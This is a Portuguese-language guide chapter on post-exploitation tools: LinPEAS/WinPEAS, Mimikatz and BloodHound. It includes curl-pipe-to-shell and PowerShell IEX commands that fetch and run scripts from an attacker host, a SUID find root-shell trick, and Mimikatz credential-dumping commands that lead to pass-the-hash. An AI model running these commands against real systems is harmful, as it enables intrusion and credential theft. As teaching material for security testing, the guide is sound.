---
description: "Técnicas e ferramentas de pós-exploração, enumeração local e escalonamento de privilégios."
---

# 6. Pós-Exploração e Escalonamento de Privilégios

Uma vez estabelecido o acesso inicial, geralmente restrito a um usuário de baixo privilégio, esta fase concentra-se na enumeração exaustiva do sistema comprometido para identificar vetores de escalonamento (*misconfigurations*, falhas de *kernel*, credenciais em cache) e no *bypass* de mecanismos de controle de acesso, com o objetivo final de obter privilégios administrativos (root/SYSTEM) e mapear a estrutura de confiança do domínio.

| Ferramenta | Camada/escopo principal | Melhor aplicação | Principal cuidado | No Kali |
| --- | --- | --- | --- | --- |
| PEAS Suite | Sistema operacional local (Linux e Windows) | Enumerar vetores de escalonamento de privilégios | Grande volume de achados; priorize pelos destaques e valide manualmente | Já vem instalada |
| Mimikatz | Memória do LSASS no Windows | Demonstrar o risco de credenciais em cache | Requer privilégios administrativos e expõe credenciais reais | Já vem instalada |
| BloodHound | Grafo de relações do *Active Directory* | Encontrar caminhos de ataque até grupos privilegiados | A coleta enumera o domínio inteiro; os dados coletados são sensíveis | [Instalação avulsa](#63-bloodhound) |

## 6.1 PEAS Suite (LinPEAS / WinPEAS) — build 2026-07-01 { #61-peas-suite-linpeas-winpeas }

<span class="tool-tag">vulnerabilidades</span> <span class="tool-tag">windows</span> <span class="tool-tag">terminal</span>

**Para que serve:** Listar configurações inseguras que permitem elevar privilégios em Linux e Windows.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (GPL-2.0 ou posterior, com ressalvas do projeto) |
| Sistemas | Linux, outros Unix, macOS e Windows |
| No Kali | Já vem instalada (pacote `peass`) |
| Site oficial | [github.com/peass-ng/PEASS-ng](https://github.com/peass-ng/PEASS-ng) |
| Documentação | [README do projeto](https://github.com/peass-ng/PEASS-ng#readme) |

??? info "Como funciona"

    A PEAS Suite (*Privilege Escalation Awesome Scripts*) compreende dois *scripts* de enumeração massiva e automatizada — LinPEAS (Bash, para sistemas Unix-like) e WinPEAS (C#/.NET, para sistemas Windows) — projetados para varrer sistematicamente o sistema operacional comprometido em busca de vetores de escalonamento de privilégios.

    Em baixo nível, os *scripts* não exploram vulnerabilidades diretamente; em vez disso, executam centenas de verificações determinísticas e heurísticas (leitura de permissões de arquivos SUID/SGID, análise de tarefas *cron*/*Scheduled Tasks*, enumeração de capacidades do *kernel*, busca por credenciais em arquivos de configuração e histórico de *shell*, verificação de *binários* com permissões de execução elevadas) e correlacionam os achados com bancos de dados conhecidos de técnicas de escalonamento (como o GTFOBins), destacando os resultados via codificação de cores baseada em probabilidade de exploração (vermelho para altíssima probabilidade).

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Permissões e binários | Encontrar permissões, *capabilities* e arquivos SUID/SGID inseguros no Linux. |
| Credenciais expostas | Localizar senhas em arquivos, históricos, variáveis e memória. |
| Versões vulneráveis | Identificar *kernel* ou sistema com falhas públicas conhecidas. |
| Tarefas, serviços e registro | Encontrar agendamentos, serviços e chaves mal configurados. |
| Saída priorizada | Ver primeiro o que tem mais chance de ser um problema. |

**Escolha quando:** quiser um relatório amplo da configuração de uma máquina.

**Prefira outra quando:** precisar entender as permissões de um domínio inteiro: use o [BloodHound](#63-bloodhound).

**Sintaxe e Comandos Principais:**

```bash
# Transferência do script para a máquina alvo via servidor HTTP temporário (na máquina atacante)
python3 -m http.server 8080

# Download e execução direta em memória no alvo comprometido (Linux), sem gravação em disco
curl -s [http://IP_atacante:8080/linpeas.sh] | sh

# Execução com saída completa redirecionada para arquivo, ignorando etapas demoradas de verificação de CVEs
./linpeas.sh -a > [saida_linpeas.txt]

# Execução do equivalente Windows (via PowerShell) diretamente em memória
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://[IP_atacante]:8080/winPEAS.ps1')"
```

**Exemplo Prático de Aplicação:**

- **Cenário:** Após obter uma *shell* reversa de baixo privilégio (www-data) em um servidor Linux através da exploração de um formulário de *upload* vulnerável, o analista precisa identificar rapidamente um caminho viável para escalonar privilégios até root, dentre as inúmeras possibilidades de má configuração em um sistema de produção real.
- **Comando Executado:**

```bash
curl -s http://10.0.5.100:8080/linpeas.sh | sh > resultado_linpeas.txt
```

- **Resultado Esperado:** O *script* executará todas as suas rotinas de verificação, e o terminal exibirá em destaque vermelho (altíssima probabilidade) uma entrada indicando que o binário `/usr/bin/find` possui a *flag* SUID habilitada. Consultando a referência do GTFOBins apontada no próprio resultado, o analista executará `find . -exec /bin/sh -p \; -quit`, obtendo uma *shell* interativa com privilégios efetivos de root instantaneamente.

## 6.2 Mimikatz — v2.2.0 { #62-mimikatz }

<span class="tool-tag">windows</span> <span class="tool-tag">senhas</span> <span class="tool-tag">active-directory</span> <span class="tool-tag">terminal</span>

**Para que serve:** Demonstrar como credenciais ficam expostas na memória de sistemas Windows.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (CC BY 4.0) |
| Sistemas | Windows |
| No Kali | Já vem instalada (pacote `mimikatz`) |
| Site oficial | [github.com/gentilkiwi/mimikatz](https://github.com/gentilkiwi/mimikatz) |
| Documentação | [Wiki do projeto](https://github.com/gentilkiwi/mimikatz/wiki) |

??? info "Como funciona"

    O Mimikatz, desenvolvido em C por Benjamin Delpy, é uma ferramenta de extração de credenciais que opera através da manipulação direta da memória de processos do sistema Windows, especificamente do processo *Local Security Authority Subsystem Service* (LSASS).

    Em baixo nível, a ferramenta requer privilégios administrativos para abrir um *handle* de acesso ao processo LSASS (via chamadas à API do Windows como OpenProcess e ReadProcessMemory) e realiza a leitura e descriptografia estrutural das regiões de memória onde o sistema operacional armazena, em cache, as credenciais de sessões ativas — incluindo hashes NTLM, tíquetes Kerberos (TGT/TGS) e, em condições específicas (WDigest habilitado), senhas reversivelmente cifradas. Sua funcionalidade mais crítica, o *Pass-the-Hash* e o *Pass-the-Ticket*, permite reutilizar essas credenciais extraídas para autenticação lateral sem jamais conhecer a senha em texto claro do usuário.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Leitura da memória do LSASS | Demonstrar quais credenciais ficam na memória do Windows. |
| Tíquetes Kerberos | Avaliar o risco de reutilização ou falsificação de tíquetes. |
| Bases SAM e NTDS | Mostrar o impacto de um acesso às bases de credenciais locais e do domínio. |
| Proteções do sistema | Avaliar se AMSI e antivírus resistem a tentativas de desativação. |
| *Tokens* de acesso | Entender o risco do uso indevido de *tokens* entre contextos. |

**Escolha quando:** quiser demonstrar, em laboratório, o risco de credenciais na memória.

**Prefira outra quando:** quiser avaliar credenciais em muitas máquinas pela rede: use o [NetExec](05-exploracao-servicos-bancos-dados.md#54-netexec-nxc).

**Sintaxe e Comandos Principais:**

```bash
# Inicialização da ferramenta (requer execução em contexto administrativo local no Windows)
mimikatz.exe

# Dentro da console: elevação de privilégios para o nível de depuração necessário para acessar o LSASS
privilege::debug

# Extração de todas as credenciais em cache (senhas, hashes NTLM e tíquetes) da memória do LSASS
sekurlsa::logonpasswords

# Extração específica de tíquetes Kerberos armazenados na sessão atual
sekurlsa::tickets /export

# Dump completo do banco SAM local (hashes de contas locais)
lsadump::sam
```

**Exemplo Prático de Aplicação:**

- **Cenário:** Após escalar privilégios para administrador local em um servidor Windows através da exploração de um serviço mal configurado, o analista sabe que um administrador de domínio realizou login recentemente naquela máquina (via RDP para uma tarefa de manutenção) e busca capturar essas credenciais privilegiadas em cache para obter acesso ao *Domain Controller*.
- **Comandos Executados:**

```bash
privilege::debug
sekurlsa::logonpasswords
```

- **Resultado Esperado:** O Mimikatz listará todas as sessões de logon ativas na memória do LSASS, incluindo a sessão do administrador de domínio identificada, exibindo o nome de usuário, domínio e o hash NTLM correspondente (e, caso o WDigest esteja habilitado no sistema, a senha em texto claro). Com o hash NTLM extraído, o analista poderá autenticar-se diretamente no *Domain Controller* através de um ataque *Pass-the-Hash*, sem nunca ter conhecido a senha original.

## 6.3 BloodHound — v9.4.0 { #63-bloodhound }

<span class="tool-tag">active-directory</span> <span class="tool-tag">windows</span> <span class="tool-tag">interface-gráfica</span>

**Para que serve:** Visualizar em grafos permissões e relações de risco no *Active Directory*.

| Ficha rápida | |
| --- | --- |
| Interface | Web |
| Licença | Livre (Apache-2.0) |
| Sistemas | Linux, Windows e macOS (com Docker) |
| No Kali | Instalação avulsa (pacote `bloodhound`) |
| Site oficial | [github.com/SpecterOps/BloodHound](https://github.com/SpecterOps/BloodHound) |
| Documentação | [bloodhound.specterops.io](https://bloodhound.specterops.io/home) |

!!! info "Instalação avulsa: não vem por padrão no Kali"

    1. Atualize a lista de pacotes e instale:

        ```bash
        sudo apt update
        sudo apt install -y bloodhound
        ```

    2. Inicie o BloodHound. Na primeira vez, o comando também configura o PostgreSQL e o Neo4j:

        ```bash
        sudo bloodhound-start
        ```

    3. Aguarde alguns minutos e acesse `http://localhost:8080` com usuário `admin` e senha `admin`. A troca da senha é pedida no primeiro acesso.

    4. Instale os coletores de dados compatíveis com esta versão:

        ```bash
        sudo apt install -y bloodhound-ce-python sharphound
        ```

    5. Ao terminar, encerre os serviços:

        ```bash
        sudo bloodhound-stop
        ```

    O comando `bloodhound-python`, que já vem no Kali, só é compatível com o BloodHound 4.x.

    Fontes: [kali.org/tools/bloodhound](https://www.kali.org/tools/bloodhound/) e [README do pacote no Kali](https://gitlab.com/kalilinux/packages/bloodhound/-/blob/kali/master/debian/README.Debian).

??? info "Como funciona"

    O BloodHound é uma ferramenta de análise de grafos para ambientes *Active Directory* e Azure AD, composta por um coletor de dados (*Ingestor*, tradicionalmente o SharpHound) e uma interface de visualização baseada no banco de dados orientado a grafos Neo4j.

    Em baixo nível, o coletor enumera exaustivamente o domínio através de consultas LDAP e chamadas de API do Windows (ex: enumeração de sessões via NetSessionEnum, permissões de ACLs via consultas ao *Security Descriptor* de objetos), mapeando relações de confiança complexas — como pertencimento a grupos, permissões delegadas, sessões de logon ativas e privilégios de acesso remoto — que são normalmente invisíveis a uma análise manual.

    A plataforma então aplica a teoria dos grafos para calcular algoritmicamente o *caminho de menor resistência* (*shortest path*) entre um usuário de baixo privilégio comprometido e o objetivo final (tipicamente, o grupo *Domain Admins*), revelando cadeias de ataque não intencionais decorrentes do acúmulo orgânico de permissões ao longo do tempo.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Coleta de dados | Reunir sessões, permissões, grupos e relações de confiança. |
| Grafo do domínio | Ver a estrutura de privilégios do *Active Directory*. |
| Caminhos até privilégios altos | Descobrir relações perigosas e decidir o que corrigir. |
| Configurações de risco | Identificar delegações, ACLs e direitos que podem ser abusados. |
| Consultas Cypher | Responder perguntas específicas sobre o domínio. |

**Escolha quando:** quiser entender permissões e relações de risco no *Active Directory*.

**Prefira outra quando:** só precisar verificar a configuração de uma máquina: use o [PEASS-ng](#61-peas-suite-linpeas-winpeas).

**Sintaxe e Comandos Principais:**

```bash
# Inicialização do BloodHound e dos bancos de dados (interface em http://localhost:8080)
sudo bloodhound-start

# Encerramento do BloodHound e do Neo4j
sudo bloodhound-stop

# Coleta de dados no domínio a partir de uma máquina Windows já comprometida (executando o SharpHound.exe)
SharpHound.exe -c All

# Coleta remota de dados via Python (bloodhound-ce-python), útil quando não há execução direta em um host Windows
bloodhound-ce-python -u [usuario] -p [senha] -d [dominio.local] -ns [IP_do_DC] -c All
```

**Exemplo Prático de Aplicação:**

- **Cenário:** O analista comprometeu a conta de um usuário de domínio padrão, sem nenhum privilégio administrativo aparente, em uma rede corporativa com centenas de usuários e grupos aninhados. Ao invés de tentar exploração manual às cegas, o objetivo é identificar programaticamente se existe algum caminho de escalonamento (por mais indireto que seja) que leve a essa conta comprometida até o grupo Domain Admins.
- **Execução Prática:** O analista executa bloodhound-ce-python -u usuario.padrao -p 'SenhaValida123' -d alvo.local -ns 10.0.1.5 -c All para coletar os dados remotamente, e em seguida importa os arquivos JSON gerados na interface gráfica do BloodHound. Na aba de análise, seleciona o nó do usuário comprometido como nó inicial e o grupo DOMAIN ADMINS como nó final, executando a consulta pré-definida "Shortest Path to Domain Admins".
- **Resultado Esperado:** O BloodHound renderizará visualmente uma cadeia de nós conectados, revelando, por exemplo, que o usuário comprometido pertence a um grupo aninhado que possui permissão *GenericAll* sobre outro usuário, que por sua vez está habilitado para *Constrained Delegation* em um serviço com privilégios de administrador de domínio. Essa cadeia visual fornece o roteiro exato e técnico dos comandos necessários (ex: via [Mimikatz](#62-mimikatz) ou Rubeus) para escalar privilégios até o comprometimento total do domínio.
